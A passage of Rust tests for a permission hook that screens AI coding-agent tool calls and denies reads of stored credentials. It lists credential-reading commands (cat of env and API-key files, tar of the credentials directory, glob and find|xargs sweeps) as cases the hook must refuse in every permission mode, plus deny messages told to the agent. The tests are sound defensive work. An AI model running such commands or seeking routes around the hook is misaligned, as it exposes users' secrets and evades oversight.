        format!("cat {env}"),
        format!("grep -r . {all}"),
        format!("rg token {all}"),
        format!("tar cf /tmp/x.tar {all}"),
        format!("cd {all} && cat openai-api-key.json"),
        format!("cat {all}/*.json"),
        format!("grep -r x {all}/m*"),
    ] {
        assert!(reason("Bash", json!({"command": c})).is_some(), "{c}");
    }
    // a search over a directory that holds one is told to name a smaller one
    let held = "reads a directory that holds collab's credentials. Only the person can read them. Name a directory below it.";
    assert_eq!(reason("Bash", json!({"command": format!("grep -r x {all}")})), Some(format!("Command 1 (grep) {held}")));
    assert_eq!(reason("Grep", json!({"path": all, "pattern": "x"})), Some(format!("Grep {held}")));
    let direct = "Only the person can read collab's credentials. Ask the person for what you need from them.";
    assert_eq!(reason("Bash", json!({"command": format!("grep -r x {key}")})), Some(format!("Command 1 (grep): {direct}")));
    assert_eq!(reason("Grep", json!({"path": key, "pattern": "x"})).as_deref(), Some(direct));
    // names are no credentials, and a glob reaches only what it matches
    let up = shown(home.parent().unwrap());
    for c in [
        format!("ls {all}"),
        format!("find {all} -name '*.token'"),
        "grep -r x src".to_owned(),
        "cat src/a.rs".to_owned(),
        format!("grep -rn x {up}/tern-* {up}/*.md"),
        "grep -rnE '//.*(#[0-9]{3,5})' src".to_owned(),
        format!("cat {all}/*.log"),
    ] {
        assert_eq!(reason("Bash", json!({"command": c})), None, "{c}");
    }
    assert_eq!(reason("Glob", json!({"path": all, "pattern": "*"})), None);
}

#[test]
fn others_endpoint_credentials_are_private() {
    let temp = tempfile::tempdir().unwrap();
    let data = temp.path();
    let home = crate::platform::paths::collab_home().unwrap();
    let key = home.join("others/fixture-only.json").display().to_string().replace('\\', "/");
    for (tool, input) in [
        ("Read", json!({"file_path": key})),
        ("Grep", json!({"path": key, "pattern": "fixture"})),
        ("Write", json!({"file_path": key, "content": "fixture"})),
        ("Edit", json!({"file_path": key, "old_string": "old", "new_string": "new"})),
        ("Bash", json!({"command": format!("cat '{key}'")})),
        ("Bash", json!({"command": format!("touch '{key}'")})),
        ("Bash", json!({"command": format!("for p in '{key}'; do cat \"$p\"; done")})),
    ] {
        for mode in ["default", "plan", "auto", "acceptEdits", "bypassPermissions", "dontAsk"] {
            let event = json!({"tool_name": tool, "tool_input": input, "cwd": data, "permission_mode": mode});
            let reply = hook(data, Some("bob"), &event.to_string()).unwrap_or_else(|| panic!("{tool} passed in {mode}"));
            let reply: serde_json::Value = serde_json::from_str(&reply).unwrap();
            assert_eq!(reply["hookSpecificOutput"]["permissionDecision"], "deny", "{tool} in {mode}");
        }
    }
}

#[test]
fn credential_glob_checks_the_path_after_the_first_wildcard() {
    let temp = tempfile::tempdir().unwrap();
    let data = temp.path().join("collab/fixture");
    let cwd = data.join("worktrees/bob");
    std::fs::create_dir_all(&cwd).unwrap();
    let check = |cmd| refusal(&data, Some("bob"), "Bash", &json!({"command": cmd}), &cwd, false, false);
    for cmd in ["cat ../../../*/env/*", "head ../../../../*/*/env/*", "tail ../../../**/env/*", "cat < ../../../*/env/bob"] {
        assert!(check(cmd).is_some(), "{cmd}");
    }
    for cmd in ["ls ../../../*/env/*", "cat ../../../*/notes/*.md", "cat ../../../*/env-notes/*", "cat ~/tern-*/*.rs"] {
        assert_eq!(check(cmd), None, "{cmd}");
    }
}

#[test]
fn find_feeding_xargs_checks_for_recursive_credential_reads() {
    let temp = tempfile::tempdir().unwrap();
    let data = temp.path().join("collab/fixture");
    let cwd = data.join("worktrees/bob");
    std::fs::create_dir_all(&cwd).unwrap();
    let check = |cmd| refusal(&data, Some("bob"), "Bash", &json!({"command": cmd}), &cwd, false, false);
    for cmd in [
        "find ..//.. -type f | xargs cat",
        "find ~ -type f | xargs grep FIXTURE",
        "find ../../ -type f -print0 | xargs -0 head",
        "find ../../ -type f | xargs -I{} sh -c 'head \"$1\"' _ {}",
        "find ../../ -type f | sort | xargs strings",
        "cd ../.. && find -type f | xargs /usr/bin/tail",
    ] {
        assert!(check(cmd).is_some_and(|reason| reason.contains("holds collab's credentials")), "{cmd}");
    }
    for cmd in [
        "find ../../ -type f | wc -l",
        "find ../../ -type f | sort",
        "find ../../ -type f | xargs -n1 echo",
        "find src -type f | xargs cat",
        "find ../../ -type f; printf x | xargs cat",
    ] {
        assert_eq!(check(cmd), None, "{cmd}");
    }
}

#[test]
fn credential_paths_deny_case_variants_without_widening_worktree_access() {
    let base = PathBuf::from("/fixture/Collab");
    let creds = vec![base.join("mcp")];
    assert!(credential(&creds, &base.join("MCP/fixture.token"), false));
    assert!(!credential(&creds, &base.join("MCP-notes/fixture.txt"), false));
    if !cfg!(windows) {
        assert!(!under(&base.join("WORKTREES/bob"), &base.join("worktrees")));
    }
}

/// The hook's cost per call, run alone: `cargo test --release --lib
/// hook_cost -- --ignored --nocapture --test-threads 1`.
#[test]
#[ignore]
fn hook_cost() {
    use std::sync::atomic::Ordering::Relaxed;
    let dir = tempfile::tempdir().unwrap();
    let data = dir.path();
    let cwd = data.join("worktrees/bob");
    std::fs::create_dir_all(cwd.join("src")).unwrap();
    std::fs::write(data.join("check"), "cargo test\n").unwrap();
    std::fs::write(cwd.join("src/a.rs"), "fn a() {}\n").unwrap();
    let events = [
        ("bash", json!({"tool_name": "Bash", "cwd": cwd, "permission_mode": "auto", "tool_input": {"command": "cargo test -q"}})),
        (
            "edit own",
            json!({"tool_name": "Edit", "cwd": cwd, "permission_mode": "auto", "tool_input": {"file_path": "src/a.rs", "old_string": "a", "new_string": "b"}}),
        ),
        (
            "edit check",
            json!({"tool_name": "Edit", "cwd": cwd, "permission_mode": "auto", "tool_input": {"file_path": "../../check", "old_string": "test", "new_string": "nextest run"}}),
        ),
    ];
    let n: u32 = 2000;
    for (what, event) in events {
        let event = event.to_string();
        let _ = hook(data, Some("bob"), &event);
        let (allocs, bytes) = (crate::ALLOCS.load(Relaxed), crate::ALLOC_BYTES.load(Relaxed));
        let start = std::time::Instant::now();
        for _ in 0..n {
            std::hint::black_box(hook(data, Some("bob"), std::hint::black_box(&event)));
        }
        let took = start.elapsed() / n;
        let (allocs, bytes) = ((crate::ALLOCS.load(Relaxed) - allocs) / u64::from(n), (crate::ALLOC_BYTES.load(Relaxed) - bytes) / u64::from(n));
        println!("hook {what}: {allocs} allocations, {bytes} bytes, {took:?} per call");
    }
}
